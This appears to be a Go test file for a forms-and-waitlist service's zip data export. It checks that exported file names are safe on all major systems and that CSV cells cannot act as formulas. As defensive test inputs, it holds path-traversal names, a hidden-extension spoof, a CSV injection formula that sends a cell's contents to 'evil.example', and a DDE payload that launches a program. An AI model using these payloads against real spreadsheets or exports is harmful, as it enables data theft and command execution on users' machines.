package takeout_test

import (
	"fmt"
	"maps"
	"os"
	"path"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode"
	"unicode/utf16"

	"github.com/barancezayirli/formward/internal/store"
)

// reserved are the names that Windows keeps for itself, whatever follows a dot in them.
var reserved = regexp.MustCompile(`(?i)^(con|prn|aux|nul|com[0-9¹²³]|lpt[0-9¹²³])\s*(\.|$)`)

// opensAnywhere says what keeps a name of a part of the zip from being made on Windows, macOS or
// Linux in the folder where it is opened, or "". The rules are those of their file systems.
func opensAnywhere(name string) string {
	if path.IsAbs(name) || path.Clean(name) != name {
		return "it leads out of its folder"
	}
	for _, part := range strings.Split(name, "/") {
		switch {
		case strings.Trim(part, ". ") == "":
			return "a part of it is no name"
		case strings.ContainsAny(part, `\:*?"<>|`):
			return "it has a sign that Windows has in no name"
		case strings.ContainsFunc(part, func(r rune) bool {
			return unicode.IsControl(r) || unicode.Is(unicode.Cf, r) || r == unicode.ReplacementChar
		}):
			return "it has a sign that nobody sees"
		case strings.HasSuffix(part, ".") || strings.HasSuffix(part, " ") || strings.HasPrefix(part, " "):
			return "a part of it begins or ends in a blank, or ends in a dot"
		case reserved.MatchString(part):
			return "Windows keeps this name for itself"
		case len(part) > 255:
			return fmt.Sprintf("Linux has names of 255 bytes, and it has %d", len(part))
		case len(utf16.Encode([]rune(part))) > 150: // Windows counts the folder too, up to 260
			return "with the folder it is in it is too long for Windows"
		}
	}
	return ""
}

// TestEveryFormAndWaitlistHasAFileOfItsOwn, whatever it is called: on every computer the file
// opens into one for each, in its own folder.
func TestEveryFormAndWaitlistHasAFileOfItsOwn(t *testing.T) { // PAY-AC34
	t.Parallel()
	o := newOffice(t)
	names := map[string]string{
		"same": "Contact", "same-again": "Contact", "same-otherwise": "CONTACT", "same-as-the-second": "Contact 2", "same-as-a-second": "Contact (2)", "same-by-hand": "Contact-2",
		"up": "../x", "far-up": "../../../../etc/passwd", "at-the-root": "/etc/passwd", "of-windows": `C:\Windows\x`, "dots": "..", "dot": ".",
		"signs": `a/b:c*?"<>|`, "device": "CON", "device-with-more": "nul.txt", "ends": "Contact. ", "blank": " ", "nothing": "",
		"arabic": "نموذج الاتصال", "long": strings.Repeat("x", 300), "long-again": strings.Repeat("x", 300), "long-arabic": strings.Repeat("ش", 300), "faces": strings.Repeat("👩‍👩‍👧", 60),
		"turned": "\u202egpj.exe", "breaks": "Contact\r\nus\x00\t", "an-address": "https://contact.example/?a=b", "a-file": "messages.csv", "half-a-letter": "Contact \xff\xfe",
	}
	for id, name := range names {
		o.form(o.own, "f-"+id, name)
		o.accepts(o.own, "f-"+id, "m-"+id, time.Hour, map[string]string{"message": "of " + id})
		o.must(o.own.CreateWaitlist(store.Waitlist{ID: "w-" + id, Name: name}))
		o.joins(o.own, "w-"+id, "e-"+id, id+"@visitors.example", time.Hour, nil)
	}
	f := o.takes()
	seen := map[string]string{}
	for _, name := range f.names {
		if wrong := opensAnywhere(name); wrong != "" {
			t.Errorf("PAY-AC34 the name %q: %s", name, wrong)
		}
		if other, there := seen[strings.ToLower(name)]; there {
			t.Errorf("PAY-AC34 %q and %q are one file on Windows and on macOS", name, other)
		}
		seen[strings.ToLower(name)] = name
	}
	if want := len(always) + 3*len(names); len(f.names) != want {
		t.Errorf("PAY-AC34 there are %d files for %d forms and as many waitlists, want %d", len(f.names), len(names), want)
	}
	for _, id := range slices.Sorted(maps.Keys(names)) {
		if s := f.messages("f-" + id); len(s.rows) != 1 || s.cell(s.rows[0], "id") != "m-"+id || s.field(s.rows[0], "message") != "of "+id {
			t.Errorf("PAY-AC34 the file of the form %s, %s, has %q", id, s.name, s.rows)
		}
		if s := f.people("w-" + id); len(s.rows) != 1 || s.cell(s.rows[0], "email") != id+"@visitors.example" {
			t.Errorf("PAY-AC34 the file of the waitlist %s, %s, has %q", id, s.name, s.rows)
		}
	}
	// Who opens it finds a form by its name.
	forms := f.sheet("forms.csv")
	for id, want := range map[string]string{"f-same": "contact", "f-arabic": "نموذج الاتصال", "f-signs": "b"} {
		if got := forms.cell(forms.row("id", id), "messages_file"); !strings.Contains(strings.ToLower(got), want) {
			t.Errorf("PAY-AC34 the form %q has its messages in %q, which says nothing of it", names[strings.TrimPrefix(id, "f-")], got)
		}
	}
}

// onAMac is a name as the file system of macOS compares it: each letter in its parts, the marks of
// one in one order, and capitals as small ones. It knows the letters of the test below alone.
func onAMac(name string) string {
	parts := strings.NewReplacer("é", "e\u0301", "É", "E\u0301", "ậ", "a\u0323\u0302", "a\u0302\u0323", "a\u0323\u0302",
		"문", "\u1106\u116e\u11ab", "의", "\u110b\u1174", "ß", "ss")
	return strings.ToLower(parts.Replace(name))
}

// TestNamesThatLookTheSameAreFilesOfTheirOwn: a letter with an accent can be one sign or two, a
// Korean one its parts, and "ß" is "SS" in capitals. For macOS each of these is one name, also with
// the ending that sets others apart.
func TestNamesThatLookTheSameAreFilesOfTheirOwn(t *testing.T) { // PAY-AC34
	t.Parallel()
	for one, two := range map[string]string{"CAFÉ": "cafe\u0301", "ậ": "a\u0302\u0323", "문의": "\u1106\u116e\u11ab\u110b\u1174", "Straße": "STRASSE"} {
		if one == two || onAMac(one) != onAMac(two) {
			t.Fatalf("%q and %q are not one name here, so this tests nothing", one, two)
		}
	}
	o := newOffice(t)
	has := func(id, name string) {
		o.form(o.own, "f-"+id, name)
		o.accepts(o.own, "f-"+id, "m-"+id, time.Hour, map[string]string{"message": "of " + id})
		o.must(o.own.CreateWaitlist(store.Waitlist{ID: "w-" + id, Name: name}))
		o.joins(o.own, "w-"+id, "e-"+id, id+"@visitors.example", time.Hour, nil)
	}
	has("one-sign", "Café")
	has("sharp", "Straße")
	has("korean", "문의")
	alone := o.takes()
	for id, want := range map[string]string{"one-sign": "Café", "sharp": "Straße", "korean": "문의"} {
		if got := alone.messages("f-" + id).name; got != "messages/"+want+".csv" {
			t.Errorf("PAY-AC34 the only form %q has its messages in %q", want, got)
		}
	}
	ids := []string{"one-sign", "sharp", "korean"}
	for id, name := range map[string]string{
		"two-signs": "Cafe\u0301", "two-signs-again": "Cafe\u0301", "capitals": "CAFE\u0301", "capitals-in-one": "CAFÉ", "by-hand": "Café (2)", "by-hand-too": "Cafe\u0301 (3)",
		"marks": "Cha\u0302\u0323m", "marks-otherwise": "Cha\u0323\u0302m", "marks-in-one": "Chậm", "korean-in-parts": "\u1106\u116e\u11ab\u110b\u1174", "sharp-otherwise": "STRASSE",
	} {
		has(id, name)
		ids = append(ids, id)
	}
	f := o.takes()
	into, seen := t.TempDir(), map[string]string{}
	for _, name := range f.names {
		if wrong := opensAnywhere(name); wrong != "" {
			t.Errorf("PAY-AC34 the name %q: %s", name, wrong)
		}
		if other, there := seen[onAMac(name)]; there {
			t.Errorf("PAY-AC34 %+q and %+q are one file on macOS", name, other)
		}
		seen[onAMac(name)] = name
		// And on the computer that runs this, whatever it is.
		o.must(os.MkdirAll(filepath.Join(into, filepath.Dir(name)), 0o700))
		made, err := os.OpenFile(filepath.Join(into, name), os.O_CREATE|os.O_EXCL, 0o600)
		if err != nil {
			t.Errorf("PAY-AC34 unpacked here: %v", err)
			continue
		}
		o.must(made.Close())
	}
	if want := len(always) + 3*len(ids); len(f.names) != want {
		t.Errorf("PAY-AC34 there are %d files, want %d", len(f.names), want)
	}
	for _, id := range ids {
		if s := f.messages("f-" + id); len(s.rows) != 1 || s.cell(s.rows[0], "id") != "m-"+id {
			t.Errorf("PAY-AC34 the file of the form %s, %+q, has %q", id, s.name, s.rows)
		}
		if s := f.people("w-" + id); len(s.rows) != 1 || s.cell(s.rows[0], "email") != id+"@visitors.example" {
			t.Errorf("PAY-AC34 the file of the waitlist %s, %+q, has %q", id, s.name, s.rows)
		}
	}
}

// asText is what a cell may be for something that was typed: just that, or, where a spreadsheet
// could take it for a formula, with the quote that makes it text.
func asText(cell, typed string) bool { return cell == typed || cell == "'"+typed }

// TestEveryCellIsWhatWasTyped: nothing is calculated, no line or column is broken, and the
// letters are those that were typed.
func TestEveryCellIsWhatWasTyped(t *testing.T) { // PAY-AC34
	t.Parallel()
	o := newOffice(t)
	formulas := []string{`=1+1`, `+1`, `-1+2`, `@SUM(A1)`, `=HYPERLINK("https://evil.example?"&A1,"open")`, "\t=1+1", "＝1+1", `=cmd|' /C calc'!A0`}
	plain := []string{"Zażółć gęślą jaźń", "Größe, 5; \"in quotes\"", "one\ntwo\r\nthree", "👩‍👩‍👧 hello", "مرحبا", `C:\new\table`, "'quoted'", "", " a blank before", "NULL", "00123", strings.Repeat("long ", 9000)}
	o.form(o.own, "f1", "=1+1")
	o.must(o.own.CreateWaitlist(store.Waitlist{ID: "w1", Name: "@SUM(A1)", ConfirmSubject: "+1", ConfirmBody: "=2+2"}))
	for i, value := range slices.Concat(formulas, plain) {
		fields := map[string]string{"message": value, "id": "of the visitor"}
		o.accepts(o.own, "f1", fmt.Sprint("m", i), time.Hour, fields)
		o.holds(o.own, "f1", fmt.Sprint("h", i), time.Hour, fields, store.NoLimit())
		o.joins(o.own, "w1", fmt.Sprint("e", i), fmt.Sprint("v", i, "@visitors.example"), time.Hour, fields)
	}
	o.accepts(o.own, "f1", "m-names", time.Hour, map[string]string{"=2+3": "x", "Straße \"A\",\nB": "y"})
	_, err := o.own.BroadcastToWaitlist(store.Broadcast{ID: "b1", WaitlistID: "w1", Subject: "=3+3", Body: "-4+4"}, nil)
	o.must(err)
	_, err = o.own.AddFilterRule("block", "keyword", "=5+5", "@note")
	o.must(err)

	f := o.takes()
	in, held, people := f.messages("f1"), f.held("f1"), f.people("w1")
	for i, value := range slices.Concat(formulas, plain) {
		for where, got := range map[string]string{
			"a message": in.field(in.row("id", fmt.Sprint("m", i)), "message"), "a held one": held.field(held.row("id", fmt.Sprint("h", i)), "message"),
			"a sign-up": people.field(people.row("email", fmt.Sprint("v", i, "@visitors.example")), "message"),
		} {
			// A formula can have more than one place where a cell would begin.
			if got = strings.ReplaceAll(got, "\r\n", "\n"); i < len(formulas) && strings.ReplaceAll(got, "'", "") == strings.ReplaceAll(value, "'", "") {
				continue
			}
			if !asText(got, strings.ReplaceAll(value, "\r\n", "\n")) {
				t.Errorf("PAY-AC34 in %s %.60q is %.60q", where, value, got)
			}
		}
	}
	if got := in.field(in.row("id", "m0"), "id"); got != "of the visitor" {
		t.Errorf("PAY-AC34 a field that is called as one of our columns has %q", got)
	}
	if got := in.field(in.row("id", "m-names"), "Straße \"A\",\nB"); got != "y" {
		t.Errorf("PAY-AC34 the field with a name of two lines has %q", got)
	}
	for _, name := range f.names {
		if !strings.HasSuffix(name, ".csv") {
			continue
		}
		s := f.sheet(name)
		for _, row := range append([][]string{s.header}, s.rows...) {
			for _, cell := range row {
				if begins := strings.TrimLeft(cell, " \t\r\n\""); begins != "" && strings.ContainsAny(begins[:1], "=+@-") || strings.HasPrefix(begins, "＝") {
					t.Errorf("PAY-AC34 a spreadsheet calculates %.60q in %s", cell, name)
				}
			}
		}
	}
}

// TestAMessageOfManyFieldsIsWhole: what a spreadsheet has no column for stands in the last one.
func TestAMessageOfManyFieldsIsWhole(t *testing.T) { // PAY-AC34
	t.Parallel()
	o := newOffice(t)
	o.form(o.own, "f1", "Contact")
	fields := map[string]string{}
	for i := range 300 {
		fields[fmt.Sprintf("field-%03d", i)] = fmt.Sprintf("value-%03d.", i)
	}
	o.accepts(o.own, "f1", "m1", time.Hour, fields)
	s := o.takes().messages("f1")
	row, own := s.row("id", "m1"), 0
	rest := ""
	if last := len(s.header) - 1; s.header[last] == "Other fields" {
		rest = row[last]
	}
	for name, value := range fields {
		if i := slices.Index(s.header, name); i >= 0 {
			own++
			if row[i] != value {
				t.Errorf("PAY-AC34 the field %s has %q, want %q", name, row[i], value)
			}
		} else if !strings.Contains(rest, name+": "+value) {
			t.Errorf("PAY-AC34 the field %s stands nowhere", name)
		}
	}
	if own < 100 {
		t.Errorf("PAY-AC34 %d of 300 fields have a column of their own", own)
	}
}
